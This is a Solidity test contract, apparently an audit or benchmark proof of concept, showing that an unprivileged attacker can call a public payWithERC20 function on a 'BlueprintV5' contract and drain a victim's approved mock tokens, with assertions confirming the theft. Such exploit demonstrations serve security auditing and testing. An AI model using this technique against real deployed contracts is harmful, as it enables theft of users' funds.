// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 1000e18;

        // Victim holds payment tokens and has approved the BlueprintV5 contract
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Register balances before the attack
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Unprivileged attacker calls the public payWithERC20 directly on the implementation
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        // Harmful outcome: victim's tokens are drained to the attacker
        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds tokens");
    }
}
